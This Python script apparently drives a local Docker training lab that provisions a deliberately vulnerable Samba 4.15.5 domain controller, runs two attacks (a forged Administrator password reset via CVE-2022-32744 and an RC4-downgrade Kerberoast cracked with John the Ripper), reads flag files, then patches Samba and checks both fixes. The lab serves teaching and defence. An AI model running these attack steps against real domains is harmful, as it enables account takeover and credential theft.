#!/usr/bin/env python3
"""Small cross-platform driver for the two-scenario Kerberos lab."""

import argparse
from pathlib import Path
import re
import shlex
import shutil
import subprocess
import sys
import time

ROOT = Path(__file__).resolve().parent
ARTIFACTS = ROOT / ".artifacts"
PATCHED = 10


def run(command, *, capture=False):
    print(f"$ {shlex.join(str(part) for part in command)}", flush=True)
    return subprocess.run(
        [str(part) for part in command],
        cwd=ROOT,
        text=True,
        capture_output=capture,
    )


def compose(*args, capture=False):
    return run(["docker", "compose", *args], capture=capture)


def wait_for_dc(timeout=240):
    print("[*] Waiting for Samba AD provisioning...", flush=True)
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        result = compose(
            "exec", "-T", "dc", "samba-tool", "user", "list", capture=True
        )
        if result.returncode == 0:
            print("[OK] Samba AD is answering.")
            return 0
        time.sleep(3)

    print("[ERROR] The DC did not become ready. Last logs:", file=sys.stderr)
    compose("logs", "--tail", "100", "dc")
    return 1


def samba_version():
    result = compose("exec", "-T", "dc", "samba", "--version", capture=True)
    if result.returncode != 0:
        print(result.stderr, file=sys.stderr)
        raise RuntimeError("Cannot determine the Samba version")
    version = result.stdout.strip()
    print(f"[*] Installed version: {version}")
    match = re.search(r"(\d+)\.(\d+)\.(\d+)", version)
    if not match:
        raise RuntimeError(f"Unexpected Samba version: {version}")
    return version, tuple(int(part) for part in match.groups())


def up():
    ARTIFACTS.mkdir(exist_ok=True)
    result = compose("build", "attacker-kpasswd", "attacker-roast")
    if result.returncode != 0:
        return result.returncode

    result = compose("pull", "john")
    if result.returncode != 0:
        return result.returncode
    result = compose("up", "-d", "dc")
    if result.returncode != 0 or wait_for_dc() != 0:
        return 1

    result = compose(
        "exec", "-T", "dc", "sh", "/opt/lab/scenarios/common/provision.sh"
    )
    if result.returncode != 0:
        return result.returncode

    # Load the share and Kerberos-only authentication settings.
    result = compose("restart", "dc")
    if result.returncode != 0 or wait_for_dc() != 0:
        return 1

    samba_version()
    print("\n[READY] Vulnerable Samba 4.15.5 lab is running.")
    print("        python lab.py attack 1")
    print("        python lab.py attack 2")
    return 0


def attack_one(reuse_admin=False):
    command = ["run", "--rm", "-T"]
    if reuse_admin:
        command += ["-e", "REUSE_ADMIN=1"]
    command += [
        "attacker-kpasswd",
        "python", "/opt/lab/scenarios/01-kpasswd-takeover/exploit.py",
    ]
    result = compose(*command)
    if result.returncode != 0:
        return result.returncode

    print("[*] Using the Administrator TGT to request CIFS and read the flag...")
    return compose(
        "run", "--rm", "-T", "attacker-kpasswd",
        "smbclient", "//dc1.lab.test/adminshare",
        "--use-kerberos=required",
        "--use-krb5-ccache=/artifacts/admin-cifs.ccache",
        "-c", "get flag.txt -",
    ).returncode


def recovered_password(pot):
    """Read only a newly created John pot entry, never a configured password."""
    path = ARTIFACTS / pot
    if not path.exists():
        return None
    for line in path.read_text().splitlines():
        if line.startswith("$krb5tgs$") and ":" in line:
            password = line.rsplit(":", 1)[1]
            if password:
                return password
    return None


def attack_two(fixed=False):
    roast_args = [
        "run", "--rm", "-T", "attacker-roast",
        "python", "/opt/lab/scenarios/02-rc4-downgrade/roast.py",
    ]
    if fixed:
        roast_args.append("--fixed")
    result = compose(*roast_args)
    if result.returncode != 0:
        return result.returncode

    stem = "roast-fixed" if fixed else "roast"
    pot = "john-fixed.pot" if fixed else "john.pot"
    fmt = "krb5tgs-sha1" if fixed else "krb5tgs"
    # A stale pot file must not make a failed cracking attempt look successful.
    (ARTIFACTS / pot).unlink(missing_ok=True)
    result = compose(
        "run", "--rm", "-T", "john", "best",
        f"--format={fmt}",
        "--wordlist=/scenario/wordlist.txt",
        f"--pot=/work/{pot}",
        f"/work/{stem}.txt",
    )
    if result.returncode != 0:
        return result.returncode

    compose(
        "run", "--rm", "-T", "john", "best",
        f"--format={fmt}", f"--pot=/work/{pot}",
        "--show", f"/work/{stem}.txt",
    )
    password = recovered_password(pot)
    if password is None:
        print("[ERROR] John did not recover a password from this ticket.", file=sys.stderr)
        return 1
    print("[OK] Offline password recovery confirmed by a new John pot entry.")

    print("[*] Authenticating as svcflag with the recovered synthetic password...")
    result = compose(
        "run", "--rm", "-T", "-e", f"SVC_PASSWORD={password}",
        "attacker-roast", "sh", "-c",
        'printf "%s\\n" "$SVC_PASSWORD" | kinit "$SVC_PRINCIPAL"',
    )
    if result.returncode != 0:
        return result.returncode

    result = compose(
        "run", "--rm", "-T", "attacker-roast",
        "smbclient", "//dc1.lab.test/protected",
        "--use-kerberos=required",
        "--use-krb5-ccache=/artifacts/svcflag.ccache",
        "-c", "get flag.txt -",
    )
    if result.returncode == 0 and fixed:
        print("\n[NOTE] AES did not save the deliberately weak password from a")
        print("       four-word list. The patch fixes downgrade, not password strength.")
    return result.returncode


def fix():
    print("""\
[FIX] This command changes the KDC, not the service password:
  1. Print the installed Samba version.
  2. Run: apk update && apk add --upgrade samba-dc
  3. Restart the same DC and require exactly Samba 4.15.13.
  4. CVE-2022-32744: the forged Administrator password reset must fail.
  5. CVE-2022-45141: AES must replace the erroneous RC4 service ticket.
     Summer2022! intentionally remains weak and must still be recoverable.

Manual equivalent:
  docker compose exec dc sh -c 'apk update && apk add --upgrade samba-dc'
  docker compose restart dc
  docker compose exec dc samba --version
""")
    _version, numbers = samba_version()
    if numbers != (4, 15, 13):
        result = compose(
            "exec", "-T", "dc", "sh", "-c",
            "apk update && apk add --upgrade samba-dc",
        )
        if result.returncode != 0:
            return result.returncode
    else:
        print("[*] The installed version already contains both fixes; no apk changes.")

    result = compose("restart", "dc")
    if result.returncode != 0 or wait_for_dc() != 0:
        return 1

    _version, numbers = samba_version()
    if numbers != (4, 15, 13):
        print("[ERROR] The upgrade did not reach Samba 4.15.13.", file=sys.stderr)
        return 1

    print("[FIXED] Samba was updated. Run: python lab.py verify-fixed")
    return 0


def verify_fixed():
    _version, numbers = samba_version()
    if numbers != (4, 15, 13):
        print("[ERROR] Run python lab.py fix first.", file=sys.stderr)
        return 1

    print("\n[CHECK 1/2] CVE-2022-32744 password reset must now be rejected.")
    first = compose(
        "run", "--rm", "-T", "attacker-kpasswd",
        "python", "/opt/lab/scenarios/01-kpasswd-takeover/exploit.py",
    )
    if first.returncode == 0:
        print("[ERROR] The forged takeover still succeeded after the update.", file=sys.stderr)
        return 1
    if first.returncode not in (1, PATCHED):
        print(
            f"[ERROR] Unexpected exploit exit code {first.returncode}.",
            file=sys.stderr,
        )
        return 1
    print(f"[OK] The forged takeover was rejected (exit {first.returncode}).")

    print("\n[CHECK 2/2] CVE-2022-45141 must return AES, not RC4.")
    second = attack_two(fixed=True)
    if second != 0:
        return second

    print("\n[OK] Both fixed-version checks completed with the expected results.")
    return 0


def down():
    return compose("down", "--remove-orphans").returncode


def reset():
    result = down()
    if result != 0:
        return result
    if ARTIFACTS.exists():
        shutil.rmtree(ARTIFACTS)
    return up()


def shell(which):
    service = "attacker-roast" if which == 2 else "attacker-kpasswd"
    return compose("run", "--rm", service, "/bin/bash").returncode


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    subparsers = parser.add_subparsers(dest="command", required=True)

    subparsers.add_parser("up", help="build and provision the vulnerable lab")

    attack = subparsers.add_parser("attack", help="run an attack and read its flag")
    attack.add_argument("scenario", type=int, choices=(1, 2))
    attack.add_argument(
        "--fixed",
        action="store_true",
        help="scenario 2: request AES after installing the fix",
    )
    attack.add_argument(
        "--reuse-admin",
        action="store_true",
        help="scenario 1: reuse the password from an earlier successful takeover",
    )

    subparsers.add_parser("fix", help="explain and apply the Samba security update")
    subparsers.add_parser("verify-fixed", help="verify both patched behaviors")
    subparsers.add_parser("reset", help="recreate only this lab in its vulnerable state")
    subparsers.add_parser("down", help="remove this lab's containers and network")

    shell_parser = subparsers.add_parser("shell", help="open an attacker shell")
    shell_parser.add_argument("scenario", type=int, choices=(1, 2), nargs="?", default=1)

    args = parser.parse_args()

    if args.command == "up":
        return up()
    if args.command == "attack":
        if args.scenario == 1:
            if args.fixed:
                parser.error("attack 1 automatically recognizes the patched KDC; use verify-fixed")
            return attack_one(reuse_admin=args.reuse_admin)
        if args.reuse_admin:
            parser.error("--reuse-admin applies only to attack 1")
        return attack_two(fixed=args.fixed)
    if args.command == "fix":
        return fix()
    if args.command == "verify-fixed":
        return verify_fixed()
    if args.command == "reset":
        return reset()
    if args.command == "down":
        return down()
    if args.command == "shell":
        return shell(args.scenario)
    return 2


if __name__ == "__main__":
    try:
        sys.exit(main())
    except FileNotFoundError:
        print("[ERROR] Docker with the Compose plugin is required.", file=sys.stderr)
        sys.exit(127)
    except KeyboardInterrupt:
        sys.exit(130)
    except RuntimeError as exc:
        print(f"[ERROR] {exc}", file=sys.stderr)
        sys.exit(1)
